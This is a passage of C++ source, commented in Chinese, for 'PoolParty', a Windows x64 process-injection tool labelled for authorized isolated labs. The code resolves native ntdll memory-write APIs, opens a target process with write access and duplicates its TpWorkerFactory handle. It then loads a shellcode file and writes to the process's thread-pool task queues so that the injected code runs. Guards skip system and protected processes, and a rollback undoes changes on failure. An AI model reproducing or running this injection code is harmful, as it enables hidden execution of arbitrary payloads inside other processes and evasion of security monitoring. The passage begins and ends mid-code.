        else if (s_[pos_] == '-' || (s_[pos_] >= '0' && s_[pos_] <= '9')) ok = num(v, e);
        else e = "invalid token";
        --depth_; return ok;
    }
    bool str(std::string& o, std::string& e) {
        if (pos_ >= s_.size() || s_[pos_] != '"') { e = "expected string"; return false; }
        o.clear();
        for (++pos_; pos_ < s_.size();) {
            unsigned char c = static_cast<unsigned char>(s_[pos_++]);
            if (c == '"') return true;
            if (c < 0x20) { e = "control char"; return false; }
            if (c != '\\') { o.push_back(static_cast<char>(c)); continue; }
            if (pos_ >= s_.size()) { e = "truncated escape"; return false; }
            char k = s_[pos_++];
            if (k == '"' || k == '\\' || k == '/') o.push_back(k);
            else if (k == 'b') o.push_back('\b'); else if (k == 'f') o.push_back('\f');
            else if (k == 'n') o.push_back('\n'); else if (k == 'r') o.push_back('\r');
            else if (k == 't') o.push_back('\t');
            else if (k == 'u') { // 仅接受 ASCII 码点，非 ASCII 字符以 UTF-8 原样书写。
                if (pos_ + 4 > s_.size() || s_.compare(pos_, 2, "00")) { e = "unsupported \\u escape"; return false; }
                unsigned cp = 0;
                for (int i = 0; i < 4; ++i) {
                    char h = s_[pos_++]; cp <<= 4;
                    cp |= (h >= '0' && h <= '9') ? static_cast<unsigned>(h - '0') : (h >= 'a' && h <= 'f') ? static_cast<unsigned>(h - 'a' + 10) :
                          (h >= 'A' && h <= 'F') ? static_cast<unsigned>(h - 'A' + 10) : 999;
                }
                if (cp > 0x7F) { e = "unsupported \\u escape"; return false; }
                o.push_back(static_cast<char>(cp));
            } else { e = "bad escape"; return false; }
        }
        e = "unterminated string"; return false;
    }
    bool num(Json& v, std::string& e) { // 严格首字符校验后由 strtod 消费合法 JSON 数字（拒绝 +、.、0x、NaN）
        size_t b = pos_; if (s_[pos_] == '-') ++pos_;
        if (pos_ >= s_.size() || s_[pos_] < '0' || s_[pos_] > '9' ||
            (s_[pos_] == '0' && pos_ + 1 < s_.size() && (s_[pos_ + 1] == 'x' || s_[pos_ + 1] == 'X'))) {
            e = "bad number"; return false;
        }
        char* end = nullptr; double d = std::strtod(s_.c_str() + b, &end);
        pos_ = static_cast<size_t>(end - s_.c_str()); v.t = Json::Num; v.num = d; return true;
    }
    bool container(Json& v, std::string& e) {
        bool isObj = s_[pos_] == '{';
        ++pos_; v.t = isObj ? Json::Obj : Json::Arr;
        v.obj = isObj ? std::make_shared<std::map<std::string, Json>>() : nullptr;
        v.arr = isObj ? nullptr : std::make_shared<std::vector<Json>>();
        char close = isObj ? '}' : ']'; skip();
        if (pos_ < s_.size() && s_[pos_] == close) { ++pos_; return true; }
        while (true) {
            skip(); std::string key;
            if (isObj) {
                if (!str(key, e)) return false;
                if (v.obj->count(key)) { e = "duplicate key"; return false; }
                skip(); if (pos_ >= s_.size() || s_[pos_] != ':') { e = "expected ':'"; return false; }
                ++pos_;
            }
            Json item; if (!val(item, e)) return false;
            if (isObj) (*v.obj)[key] = item; else v.arr->push_back(item);
            skip();
            if (pos_ >= s_.size()) { e = "unterminated container"; return false; }
            if (s_[pos_] == ',') { ++pos_; continue; }
            if (s_[pos_] == close) { ++pos_; return true; }
            e = "expected ',' or close"; return false;
        }
    } };
// ------------------------------ 日志与数值工具 ------------------------------
enum class Level { DEBUG, INFO, WARN, ERROR };
static const char* levelName(Level l) { return l == Level::DEBUG ? "DEBUG" : l == Level::INFO ? "INFO" : l == Level::WARN ? "WARN" : "ERROR"; }
static bool parseLevel(const std::string& s, Level& out) {
    if (!_stricmp(s.c_str(), "DEBUG")) { out = Level::DEBUG; return true; }
    if (!_stricmp(s.c_str(), "INFO"))  { out = Level::INFO;  return true; }
    if (!_stricmp(s.c_str(), "WARN"))  { out = Level::WARN;  return true; }
    if (!_stricmp(s.c_str(), "ERROR")) { out = Level::ERROR; return true; }
    return false;
}
static std::string jsonEscape(const std::string& s) {
    std::string o; char b[8];
    for (unsigned char c : s) {
        if (c == '"') o += "\\\""; else if (c == '\\') o += "\\\\";
        else if (c == '\n') o += "\\n"; else if (c == '\r') o += "\\r"; else if (c == '\t') o += "\\t";
        else if (c < 0x20) { std::snprintf(b, sizeof b, "\\u%04x", c); o += b; }
        else o.push_back(static_cast<char>(c));
    }
    return o;
}
static std::string utcNowIso() {
    auto now = std::chrono::system_clock::now(); time_t sec = std::chrono::system_clock::to_time_t(now);
    struct tm u {}; gmtime_s(&u, &sec); char b[48];
    std::strftime(b, sizeof b, "%Y-%m-%dT%H:%M:%S", &u);
    long long ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()).count() % 1000;
    if (ms < 0) ms += 1000;
    std::snprintf(b + std::strlen(b), sizeof b - std::strlen(b), ".%03lldZ", ms); return b;
}
static std::string hexPtr(const void* p) {
    char b[32]; std::snprintf(b, sizeof b, "0x%llx", static_cast<unsigned long long>(reinterpret_cast<uintptr_t>(p))); return b;
}
static std::string hexSt(NTSTATUS st) {
    char b[32]; std::snprintf(b, sizeof b, "0x%08lx", static_cast<unsigned long>(st)); return b;
}
class Logger {
public: explicit Logger(Level min) : min_(min) {}
    void emit(Level lv, const char* ev, int rc, const std::string& msg, const std::string& err = "", const std::string& extra = "") const {
        if (static_cast<int>(lv) < static_cast<int>(min_)) return;
        std::string line = "{\"ts\":\"" + utcNowIso() + "\",\"level\":\"" + levelName(lv) + "\",\"component\":\"poolparty\",\"event\":\"" + ev +
            "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) + ",\"msg\":\"" + jsonEscape(msg) + "\"";
        if (!err.empty()) line += ",\"err\":\"" + jsonEscape(err) + "\"";
        if (!extra.empty()) line += "," + extra;
        std::fputs((line + "}\n").c_str(), stderr); std::fflush(stderr);
    }
private: Level min_; };
static bool isUserVa(const void* p) {
    uintptr_t v = reinterpret_cast<uintptr_t>(p);
    return v != 0 && v < kUserVaLimit;
}
static bool parseU64(const std::string& s, unsigned long long& out) {
    int base = (s.size() > 2 && s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) ? 16 : 10;
    size_t pos = base == 16 ? 2 : 0;
    if (pos >= s.size()) return false;
    unsigned long long a = 0;
    for (; pos < s.size(); ++pos) {
        char c = s[pos];
        unsigned d = (c >= '0' && c <= '9') ? static_cast<unsigned>(c - '0') : (base == 16 && c >= 'a' && c <= 'f') ? static_cast<unsigned>(c - 'a' + 10) :
                     (base == 16 && c >= 'A' && c <= 'F') ? static_cast<unsigned>(c - 'A' + 10) : 999;
        if (d >= static_cast<unsigned>(base) || a > (static_cast<unsigned long long>(-1) - d) / static_cast<unsigned long long>(base)) return false;
        a = a * static_cast<unsigned long long>(base) + d;
    }
    out = a; return true;
}
static bool parseDecU32(const std::string& s, DWORD& out) {
    unsigned long long v = 0;
    if (s.empty() || !std::all_of(s.begin(), s.end(), [](char c) { return c >= '0' && c <= '9'; }) || !parseU64(s, v) || v > 0xFFFFFFFFULL) return false;
    out = static_cast<DWORD>(v); return true;
}
static std::string getEnv(const char* n) { const char* v = std::getenv(n); return v ? std::string(v) : std::string(); }
static int rcFromNt(NTSTATUS st, std::string& sc) {
    if (st == STATUS_ACCESS_DENIED || st == STATUS_INVALID_HANDLE) { sc = "E_PERM"; return 4; }
    if (st == STATUS_INVALID_PARAMETER || st == STATUS_INFO_LENGTH_MISMATCH || st == STATUS_BUFFER_TOO_SMALL || st == STATUS_NOT_SUPPORTED || st == STATUS_INVALID_PAGE_PROTECTION) { sc = "E_VERIFY"; return 3; }
    sc = "E_INTERNAL"; return 2; // 含 STATUS_NO_MEMORY
}
static bool readFile(const std::string& p, std::vector<unsigned char>& out, size_t limit, DWORD& winErr) {
    HANDLE h = CreateFileA(p.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { winErr = GetLastError(); return false; }
    LARGE_INTEGER sz {};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || static_cast<unsigned long long>(sz.QuadPart) > limit) {
        winErr = ERROR_FILE_TOO_LARGE; CloseHandle(h); return false;
    }
    out.resize(static_cast<size_t>(sz.QuadPart));
    for (size_t got = 0; got < out.size();) {
        DWORD chunk = 0;
        if (!ReadFile(h, out.data() + got, static_cast<DWORD>(out.size() - got), &chunk, nullptr) || chunk == 0) {
            winErr = GetLastError(); CloseHandle(h); return false;
        }
        got += chunk;
    }
    CloseHandle(h); winErr = ERROR_SUCCESS; return true;
}
// ------------------------------ 配置合并与布局选择 ------------------------------
struct Config {
    DWORD pid = CSKF_TARGET_PID_DEFAULT, expectBuild = 0;
    std::string shellcode = CSKF_SHELLCODE_FILE_DEFAULT, configPath = CSKF_CONFIG_DEFAULT;
    std::string logLevelStr = CSKF_LOG_LEVEL_DEFAULT, layoutSource;
    std::map<std::string, size_t> offsets;
    int queueIndex = 1; bool selftest = false, explicitConfig = false; };
static void printUsage() {
    std::printf("PoolParty(R-C2X-25) x64, authorized isolated lab ONLY\n" "  --pid N --shellcode PATH --config PATH --log-level LVL       (D02 placeholders)\n"
        "  --offset name=value (repeatable) --offset-help --layout-source TEXT\n" "  --layout-build N --queue-index 0|1|2 --selftest --help\n");
}
static void printOffsetHelp() {
    std::printf("19 verified offset keys required:\n");
    for (const auto& f : kOffsetFields) std::printf("  %s\n", f.name);
}
static int loadConfig(int argc, char** argv, Config& cfg, const Logger& log, std::string& err) {
    // 解析 CLI：--key value 与 --key=value 等价；--offset 可重复。
    static const char* kVal[] = {"pid","shellcode","config","log-level","queue-index","layout-build","layout-source","offset"};
    std::map<std::string, std::string> cli; std::vector<std::string> offArgs;
    for (int i = 1; i < argc; ++i) {
        std::string a = argv[i];
        if (a == "--help") { printUsage(); return 0; }
        if (a == "--offset-help") { printOffsetHelp(); return 0; }
        if (a == "--selftest") { cfg.selftest = true; continue; }
        if (a.compare(0, 2, "--")) { err = "E_ARG: unknown argument " + a; return 1; }
        size_t eq = a.find('=');
        std::string k = eq == std::string::npos ? a.substr(2) : a.substr(2, eq - 2);
        std::string v = eq != std::string::npos ? a.substr(eq + 1) : (i + 1 < argc ? argv[++i] : "");
        bool ok = false;
        for (const char* t : kVal) if (k == t) ok = true;
        if (!ok || (eq == std::string::npos && i + 1 >= argc)) { err = "E_ARG: bad option --" + k; return 1; }
        if (k == "offset") offArgs.push_back(v); else cli[k] = v;
    }
    if (!cfg.explicitConfig && !getEnv("CSKF_CONFIG").empty()) {
        cfg.configPath = getEnv("CSKF_CONFIG"); cfg.explicitConfig = true;
    }
    Json root; bool hasJson = false; DWORD winErr = ERROR_SUCCESS;
    std::vector<unsigned char> raw;
    bool readOk = readFile(cfg.configPath, raw, kMaxConfig, winErr);
    if (cfg.explicitConfig && !readOk) { err = "E_ARG: explicit config unreadable"; return 1; }
    if (readOk) {
        std::string text(reinterpret_cast<char*>(raw.data()), raw.size());
        if (text.size() >= 3 && text[0] == '\xEF' && text[1] == '\xBB' && text[2] == '\xBF') { err = "E_JSON: BOM not allowed"; return 3; }
        if (!validUtf8(text)) { err = "E_JSON: invalid UTF-8"; return 3; }
        if (!MiniJson(text).parse(root, err) || root.t != Json::Obj) { err = "E_JSON: " + err; return 3; }
        hasJson = true;
    } else if (winErr != ERROR_FILE_NOT_FOUND && winErr != ERROR_PATH_NOT_FOUND) {
        err = "E_JSON: default config unreadable"; return 3;
    }
    auto jNum = [&](const char* k, double& d, bool& p) -> bool {
        p = false; if (!hasJson) return true;
        auto it = root.obj->find(k); if (it == root.obj->end()) return true;
        if (it->second.t != Json::Num) return false;
        d = it->second.num; p = true; return true; };
    auto jStr = [&](const char* k, std::string& s, bool& p) -> bool {
        p = false; if (!hasJson) return true;
        auto it = root.obj->find(k); if (it == root.obj->end()) return true;
        if (it->second.t != Json::Str) return false;
        s = it->second.s; p = true; return true; };
    // 四层合并：CLI > CSKF_* 环境变量 > JSON 字段 > 编译期宏；CLI 类型错 1，环境/JSON 类型错 3。
    auto mergeStr = [&](const char* opt, const char* env, const char* jk, std::string& dst) -> int {
        if (cli.count(opt)) { dst = cli[opt]; return 0; }
        std::string ev = getEnv(env);
        if (!ev.empty()) { dst = ev; return 0; }
        std::string s; bool p = false;
        if (!jStr(jk, s, p)) return 3;
        if (p) dst = s;
        return 0; };
    auto mergeU32 = [&](const char* opt, const char* env, const char* jk, DWORD& dst) -> int {
        if (cli.count(opt)) return parseDecU32(cli[opt], dst) && dst ? 0 : 1;
        std::string ev = getEnv(env);
        if (!ev.empty()) return parseDecU32(ev, dst) ? 0 : 3;
        double d = 0; bool p = false;
        if (!jNum(jk, d, p)) return 3;
        if (p) {
            if (d < 1 || d > 0xFFFFFFFFULL || d != static_cast<double>(static_cast<DWORD>(d))) return 3;
            dst = static_cast<DWORD>(d);
        }
        return 0; };
    int r = mergeU32("pid", "CSKF_TARGET_PID", "target_pid", cfg.pid);
    if (r) { err = r == 1 ? "E_ARG: invalid --pid" : "E_VERIFY: CSKF_TARGET_PID/target_pid invalid"; return r; }
    if ((r = mergeStr("shellcode", "CSKF_SHELLCODE_FILE", "shellcode_file", cfg.shellcode))) {
        err = "E_VERIFY: shellcode_file type"; return r;
    }
    if ((r = mergeStr("log-level", "CSKF_LOG_LEVEL", "log_level", cfg.logLevelStr))) {
        err = "E_VERIFY: log_level type"; return r;
    }
    Level lv;
    if (!parseLevel(cfg.logLevelStr, lv)) { err = "E_VERIFY: invalid LOG_LEVEL"; return 3; }
    DWORD qi = static_cast<DWORD>(cfg.queueIndex);
    if ((r = mergeU32("queue-index", "", "queue_index", qi))) { err = "E_VERIFY: queue_index invalid"; return r; }
    if (qi > 2) { err = "E_VERIFY: queue_index out of range"; return 3; }
    cfg.queueIndex = static_cast<int>(qi);
    if ((r = mergeU32("layout-build", "", "layout_build", cfg.expectBuild))) { err = "E_VERIFY: layout_build invalid"; return r; }
    if ((r = mergeStr("layout-source", "", "layout_source", cfg.layoutSource))) { err = "E_VERIFY: layout_source type"; return r; }
    if (cfg.layoutSource.size() > 200) { err = "E_VERIFY: layout_source too long"; return 3; }
    if (cfg.shellcode.empty() || cfg.shellcode.size() > kMaxPath) { err = "E_ARG: shellcode path invalid"; return 1; }
    if (cfg.pid == 0 || cfg.pid == 4) { err = "E_ARG: forbidden PID"; return 1; }
    int unknown = 0;
    if (hasJson) {
        for (const auto& kv : *root.obj) {
            bool known = kv.first == "target_pid" || kv.first == "shellcode_file" || kv.first == "log_level" || kv.first == "queue_index" || kv.first == "layout_build" || kv.first == "layout_source";
            for (const auto& f : kOffsetFields) if (kv.first == f.name) {
                known = true;
                if (kv.second.t != Json::Num || kv.second.num < 0) { err = "E_VERIFY: bad offset " + kv.first; return 3; }
                cfg.offsets[kv.first] = static_cast<size_t>(kv.second.num);
            }
            if (!known) ++unknown;
        }
        if (unknown) log.emit(Level::WARN, "config.unknown", 0, "unknown JSON fields ignored", "", ",\"count\":" + std::to_string(unknown));
    }
    for (const auto& ov : offArgs) { // --offset 优先于 JSON
        size_t eq = ov.find('='); std::string k = eq == std::string::npos ? "" : ov.substr(0, eq);
        unsigned long long n = 0; bool known = false;
        for (const auto& f : kOffsetFields) if (f.name == k) known = true;
        if (!known || !parseU64(ov.substr(eq + 1), n)) { err = "E_ARG: invalid --offset " + k; return 1; }
        cfg.offsets[k] = static_cast<size_t>(n);
    }
    return -1;
}
static bool validateLayout(const Layout& l, std::string& why) {
    if (!l.verified) { why = "layout not verified"; return false; }
    const size_t f[] = { l.wfb_start_routine,l.wfb_start_parameter,l.wfb_process_id,l.wfb_total_worker_count,
        l.pool_task_queue,l.pool_queue_stride,l.pool_size,l.queue_list_entry,l.task_callbacks,l.task_list_entry, l.task_size,l.task_cb_execute,l.task_cb_size,l.cleanup_callback,l.cleanup_pool,l.cleanup_size,
        l.work_task,l.work_workstate,l.work_size };
    for (size_t v : f) if (v == kUnset) { why = "offset unset"; return false; }
    if (l.wfb_start_routine != 0x48 || l.wfb_start_parameter != 0x50 || l.wfb_process_id != 0x58 || l.wfb_total_worker_count != 0x34) { why = "WFBI offsets mismatch"; return false; }
    if (l.pool_queue_stride < 0x18 || l.pool_queue_stride > 0x200 || l.pool_queue_stride % 8 || l.queue_list_entry != 0 || l.pool_task_queue % 8 || l.task_callbacks % 8 ||
        l.task_cb_execute % 8 || l.cleanup_callback % 8 || l.cleanup_pool % 8) { why = "invalid alignment/stride"; return false; }
    if (l.task_cb_size < 0x10 || l.task_cb_size > 0x100 || l.task_cb_execute + 8 > l.task_cb_size || l.task_size < 0x20 || l.task_size > 0x200 || l.task_list_entry + 0x10 > l.task_size ||
        l.cleanup_size < 0x80 || l.cleanup_size > 0x1000 || l.cleanup_callback + 8 > l.cleanup_size || l.cleanup_pool + 8 > l.cleanup_size || l.work_size < 0x100 || l.work_size > 0x1000 ||
        l.work_task + l.task_size > l.work_size || l.work_workstate + 4 > l.work_size || l.pool_size < 0x100 || l.pool_size > 0x10000 || l.pool_task_queue + 3 * l.pool_queue_stride > l.pool_size) {
        why = "structure size/offset consistency failed"; return false;
    }
    return true;
}
static void printReleaseConditions(DWORD build, const Logger& log) {
    log.emit(Level::ERROR, "layout.reject", 3, "no verified layout for target build", "E_VERSION: build " + std::to_string(build) + " has no verified offsets", ",\"build\":" + std::to_string(build));
    std::fprintf(stderr, "E_VERSION: 构建号 %lu 无已复核布局。解除条件：\n" "  1) 在目标构建号（含 UBR）用 WinDbg/PDB 复核偏移：dt ntdll!_FULL_TP_POOL / _TPP_QUEUE /"
        " _TPP_CLEANUP_GROUP_MEMBER / _TP_TASK / _TP_TASK_CALLBACKS / _FULL_TP_WORK\n" "  2) 用 --offset <name>=<value> 或 JSON 同名字段注入全部 19 项，并用 --layout-source 注明来源与日期；\n"
        "  3) 先运行 --selftest 校验配置与布局一致性；4) --offset-help 查看键名。\n", static_cast<unsigned long>(build));
}
static Layout selectLayout(DWORD build, const Config& cfg, const Logger& log) {
    Layout chosen; bool found = false;
    for (const auto& l : kLayoutTable) if (l.build == build) { chosen = l; found = true; break; }
    if (!found) { chosen.build = build; chosen.label = "unlisted Win10/11 build"; }
    for (const auto& f : kOffsetFields) {
        auto it = cfg.offsets.find(f.name);
        if (it != cfg.offsets.end()) chosen.*(f.member) = it->second;
    }
    if (!cfg.offsets.empty()) {
        chosen.verified = true;
        chosen.source = cfg.layoutSource.empty() ? "operator-injected (source not declared)" : cfg.layoutSource;
    }
    std::string why;
    if ((!found && cfg.offsets.empty()) || !validateLayout(chosen, why)) { printReleaseConditions(build, log); chosen.verified = false; return chosen; }
    log.emit(Level::INFO, "layout.select", 0, "verified layout selected", "", ",\"build\":" + std::to_string(build) + ",\"offsets\":19");
    return chosen;
}
// ------------------------------ 原生导出与护栏 ------------------------------
struct Native {
    PFN_RtlGetVersion ver = nullptr; PFN_RtlStatusToDos dos = nullptr;
    PFN_NtAllocEx alloc = nullptr; PFN_NtWrite write = nullptr; PFN_NtRead read = nullptr;
    PFN_NtProtect protect = nullptr; PFN_NtFree freeMem = nullptr;
    PFN_NtQueryProcess qp = nullptr; PFN_NtQueryObject qo = nullptr; PFN_NtQueryWf qwf = nullptr; };
static bool resolve(Native& n) {
    HMODULE h = GetModuleHandleW(L"ntdll.dll"); if (!h) return false;
    auto g = [&](const char* s) { return GetProcAddress(h, s); };
    n.ver=(PFN_RtlGetVersion)g("RtlGetVersion"); n.dos=(PFN_RtlStatusToDos)g("RtlNtStatusToDosError");
    n.alloc=(PFN_NtAllocEx)g("NtAllocateVirtualMemoryEx"); n.write=(PFN_NtWrite)g("NtWriteVirtualMemory");
    n.read=(PFN_NtRead)g("NtReadVirtualMemory"); n.protect=(PFN_NtProtect)g("NtProtectVirtualMemory");
    n.freeMem=(PFN_NtFree)g("NtFreeVirtualMemory"); n.qp=(PFN_NtQueryProcess)g("NtQueryInformationProcess");
    n.qo=(PFN_NtQueryObject)g("NtQueryObject"); n.qwf=(PFN_NtQueryWf)g("NtQueryInformationWorkerFactory");
    return n.ver && n.dos && n.alloc && n.write && n.read && n.protect && n.freeMem && n.qp && n.qo && n.qwf;
}
static int guardTarget(HANDLE& hProc, DWORD pid, const Native& n, const Logger& log, std::string& err) {
    auto bail = [&](int code, const char* ev, const char* msg) -> int {
        err = msg; if (hProc) { CloseHandle(hProc); hProc = nullptr; }
        log.emit(Level::ERROR, ev, code, msg, err, ",\"pid\":" + std::to_string(pid)); return code;
    };
    hProc = OpenProcess(kQueryLimited, FALSE, pid);
    if (!hProc) return bail(4, "process.open", "E_PERM: OpenProcess(query limited) failed");
    char image[MAX_PATH] {}; DWORD len = GetProcessImageFileNameA(hProc, image, MAX_PATH); // psapi 由 kernel32 转发
    if (!len) return bail(4, "process.guard", "E_PERM: target image name unavailable");
    std::string full(image, len);
    std::string base = full.substr(full.find_last_of("\\/") == std::string::npos ? 0 : full.find_last_of("\\/") + 1);
    static const char* kBlock[] = { "system","registry","memcompression","smss.exe","csrss.exe", "wininit.exe","services.exe","lsass.exe","winlogon.exe","svchost.exe","lsaiso.exe","dwm.exe" };
    for (const char* b : kBlock) if (!_stricmp(base.c_str(), b)) return bail(3, "process.guard", "E_VERIFY: forbidden system image");
    PS_PROTECTION_C prot {}; ULONG ret = 0;
    // ProcessProtectionInformation=0x3D：_PS_PROTECTION.Level 低 3 位 Type != 0 即受保护/PPL。
    if (NT_SUCCESS(n.qp(hProc, kProcessProtectionInfo, &prot, sizeof(prot), &ret)) && (prot.Level & 0x07))
        return bail(3, "process.guard", "E_VERIFY: protected/PPL target");
    USHORT pm = 0, nm = 0;
    if (!IsWow64Process2(hProc, &pm, &nm) || !((pm == IMAGE_FILE_MACHINE_UNKNOWN || pm == IMAGE_FILE_MACHINE_AMD64) && nm == IMAGE_FILE_MACHINE_AMD64))
        return bail(3, "process.guard", "E_VERIFY: target is not native AMD64");
    CloseHandle(hProc);
    hProc = OpenProcess(kTargetAccess, FALSE, pid); // 0x478：含 VM_WRITE/VM_OPERATION/DUP_HANDLE
    if (!hProc) return bail(4, "process.open", "E_PERM: OpenProcess(0x478) failed");
    log.emit(Level::INFO, "process.guard", 0, "target guards passed", "", ",\"pid\":" + std::to_string(pid));
    return -1;
}
static bool queryGrow(HANDLE h, ULONG cls, const Native& n, std::vector<BYTE>& buf, std::string& err) {
    ULONG len = 0x10000;
    for (int i = 0; i < 8; ++i) {
        buf.assign(len, 0); ULONG ret = 0;
        // ProcessHandleInformation(51) 查进程句柄快照；ObjectTypeInformation(2) 查句柄类型名。
        NTSTATUS st = (cls == kProcessHandleInfo) ? n.qp(h, cls, buf.data(), len, &ret) : n.qo(h, cls, buf.data(), len, &ret);
        if (st == STATUS_SUCCESS) { buf.resize(ret && ret <= len ? ret : len); return true; }
        if (st == STATUS_INFO_LENGTH_MISMATCH || st == STATUS_BUFFER_TOO_SMALL || st == STATUS_BUFFER_OVERFLOW) {
            ULONG next = (ret > len && ret <= (16u << 20)) ? ret + 0x1000 : len * 2;
            if (next <= len || next > (16u << 20)) break;
            len = next; continue;
        }
        err = hexSt(st); return false;
    }
    err = "retry exhausted"; return false;
}
static int findWorkerFactory(HANDLE hProc, const Native& n, HANDLE& hWf, const Logger& log, std::string& err) {
    std::vector<BYTE> snap, tbuf;
    if (!queryGrow(hProc, kProcessHandleInfo, n, snap, err) || snap.size() < sizeof(HANDLE_SNAP_C)) {
        log.emit(Level::ERROR, "handle.snapshot", 2, "cannot enumerate target handles", "E_INTERNAL: " + err); return 2;
    }
    auto* info = reinterpret_cast<HANDLE_SNAP_C*>(snap.data());
    size_t cnt = static_cast<size_t>(info->NumberOfHandles);
    if (cnt > 100000 || offsetof(HANDLE_SNAP_C, Handles) + cnt * sizeof(HANDLE_ENTRY_C) > snap.size()) {
        log.emit(Level::ERROR, "handle.snapshot", 3, "inconsistent handle snapshot", "E_VERIFY: count mismatch"); return 3;
    }
    for (size_t i = 0; i < cnt; ++i) {
        const auto& e = info->Handles[i];
        if (!e.HandleValue || !(e.GrantedAccess & kWfQueryAccess)) continue; // 需 0x8 查询权限
        // NtQueryObject 只接受本进程句柄；先 DuplicateHandle，类型不符则立即关闭副本。
        HANDLE dup = nullptr;
        if (!DuplicateHandle(hProc, e.HandleValue, GetCurrentProcess(), &dup, 0, FALSE, DUPLICATE_SAME_ACCESS)) continue;
        std::string terr;
        bool ok = queryGrow(dup, kObjectTypeInfo, n, tbuf, terr) && tbuf.size() >= sizeof(OBJECT_TYPE_C);
        auto* ot = ok ? reinterpret_cast<OBJECT_TYPE_C*>(tbuf.data()) : nullptr;
        bool hit = ot && ot->TypeName.Buffer && ot->TypeName.Length && ot->TypeName.Length <= 512 && ot->TypeName.Length <= tbuf.size();
        std::wstring tn;
        if (hit) tn.assign(reinterpret_cast<const wchar_t*>(ot->TypeName.Buffer), ot->TypeName.Length / sizeof(wchar_t));
        if (!hit || _wcsicmp(tn.c_str(), L"TpWorkerFactory")) { CloseHandle(dup); continue; }
        hWf = dup;
        log.emit(Level::INFO, "handle.dup", 0, "duplicated TpWorkerFactory handle"); return -1;
    }
    err = "E_VERIFY: no queryable TpWorkerFactory handle";
    log.emit(Level::ERROR, "handle.dup", 3, "target has no usable worker factory", err); return 3;
}
// ------------------------------ 读写封装与失败回滚 ------------------------------
static bool wr(HANDLE hp, PFN_NtWrite fn, PVOID addr, const void* data, SIZE_T size, const Logger& log, const char* ev, std::string& err, std::string& stxt, int& rc) {
    SIZE_T done = 0; NTSTATUS st = fn(hp, addr, const_cast<void*>(data), size, &done);
    if (!NT_SUCCESS(st) || done != size) {
        stxt = hexSt(st); rc = NT_SUCCESS(st) ? 3 : rcFromNt(st, err);
        if (NT_SUCCESS(st)) err = "E_VERIFY: short write";
        log.emit(Level::ERROR, ev, rc, "remote write failed", err + ": " + stxt, ",\"ntstatus\":\"" + stxt + "\",\"bytes\":" + std::to_string(done)); return false;
    }
    log.emit(Level::DEBUG, ev, 0, "remote write ok", "", ",\"bytes\":" + std::to_string(size)); return true;
}
static bool rd(HANDLE hp, PFN_NtRead fn, PVOID addr, void* out, SIZE_T size, std::string& err, std::string& stxt, int& rc) {
    SIZE_T done = 0; NTSTATUS st = fn(hp, addr, out, size, &done);
    if (!NT_SUCCESS(st) || done != size) {
        stxt = hexSt(st); rc = NT_SUCCESS(st) ? 3 : rcFromNt(st, err);
        if (NT_SUCCESS(st)) err = "E_VERIFY: short read"; return false;
    }
    return true;
}
// RAII 回滚：成功路径 disarm；失败路径先恢复原队首 Blink、再恢复队列头 Flink，最后释放私有页。
struct Undo {
    bool armed = false; HANDLE hp = nullptr; PFN_NtWrite w = nullptr; PFN_NtFree f = nullptr; Logger* log = nullptr;
    PVOID code = nullptr, obj = nullptr, head = nullptr, oldFlink = nullptr, oldFlinkBlink = nullptr;
    SIZE_T codeSz = 0, objSz = 0;
    ~Undo() { rollback(); }
    void disarm() { armed = false; }
    void rollback() {
        if (!armed) return;
        armed = false;
        if (w && head && oldFlinkBlink) {
            SIZE_T done = 0;
            w(hp, oldFlinkBlink, &head, sizeof(PVOID), &done);
            w(hp, head, &oldFlink, sizeof(PVOID), &done);
        }
        if (f) {
            if (obj) { SIZE_T z = 0; f(hp, &obj, &z, MEM_RELEASE); }
            if (code) { SIZE_T z = 0; f(hp, &code, &z, MEM_RELEASE); }
        }
        if (log) log->emit(Level::WARN, "cleanup.rollback", 0, "restored queue pointers and released private pages");
    } };
// ------------------------------ 主流程 ------------------------------
static int run(int argc, char** argv) {
    Level lv = Level::INFO;
    if (!getEnv("CSKF_LOG_LEVEL").empty()) parseLevel(getEnv("CSKF_LOG_LEVEL"), lv);
    else parseLevel(CSKF_LOG_LEVEL_DEFAULT, lv);
    Logger log(lv); Config cfg; std::string err;
    int rc = loadConfig(argc, argv, cfg, log, err);
    if (rc == 0) return 0;
    if (rc > 0) { log.emit(Level::ERROR, "config.load", rc, "configuration rejected", err); return rc; }
    parseLevel(cfg.logLevelStr, lv); Logger flog(lv);
    Native n;
    if (!resolve(n)) { flog.emit(Level::ERROR, "ntdll.resolve", 3, "required ntdll export missing", "E_VERIFY: ntdll exports unavailable"); return 3; }
    RTL_OSVERSIONINFOW osv {}; osv.dwOSVersionInfoSize = sizeof(osv);
    NTSTATUS st = n.ver(&osv);
    if (!NT_SUCCESS(st) || osv.dwBuildNumber < 18362) {
        flog.emit(Level::ERROR, "version.query", 3, "unsupported OS build", "E_VERSION: RtlGetVersion failed or build < 18362", ",\"build\":" + std::to_string(osv.dwBuildNumber)); return 3;
    }
    DWORD build = osv.dwBuildNumber;
    if (cfg.expectBuild && cfg.expectBuild != build) {
        flog.emit(Level::ERROR, "version.query", 3, "layout_build does not match OS", "E_VERSION: expected " + std::to_string(cfg.expectBuild),
            ",\"build\":" + std::to_string(build) + ",\"layout_build\":" + std::to_string(cfg.expectBuild)); return 3;
    }
    Layout L = selectLayout(build, cfg, flog);
    if (!L.verified) return 3; // 已打印解除条件
    if (cfg.selftest) { // 只校验配置与布局：不读桩、不开进程、不分配/写入远程内存
        flog.emit(Level::INFO, "selftest.ok", 0, "config and layout validation passed", "", ",\"build\":" + std::to_string(build) + ",\"queue_index\":" + std::to_string(cfg.queueIndex) +
            ",\"pid\":" + std::to_string(cfg.pid)); return 0;
    }
    std::vector<unsigned char> payload; DWORD winErr = ERROR_SUCCESS;
    if (!readFile(cfg.shellcode, payload, kMaxPayload, winErr)) {
        int code = (winErr == ERROR_FILE_NOT_FOUND || winErr == ERROR_PATH_NOT_FOUND) ? 1 : (winErr == ERROR_ACCESS_DENIED) ? 4 : 2;
        std::string sc = code == 1 ? "E_NOT_FOUND" : code == 4 ? "E_PERM" : "E_INTERNAL";
        flog.emit(Level::ERROR, "payload.load", code, "cannot load stub file", sc, ",\"bytes\":0"); return code;
    }
    if (payload.empty()) {
